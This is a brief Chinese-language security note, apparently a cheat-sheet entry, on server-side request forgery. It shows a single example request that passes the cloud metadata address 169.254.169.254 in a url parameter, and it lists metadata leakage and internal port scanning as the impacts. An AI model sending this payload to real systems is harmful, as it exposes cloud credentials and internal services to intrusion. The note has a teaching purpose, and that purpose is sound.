# SSRF 访问内网服务

## 利用方式
```http
http://target.com/api?url=http://169.254.169.254/latest/meta-data/
```

## 危害
- 云元数据泄露
- 内网端口扫描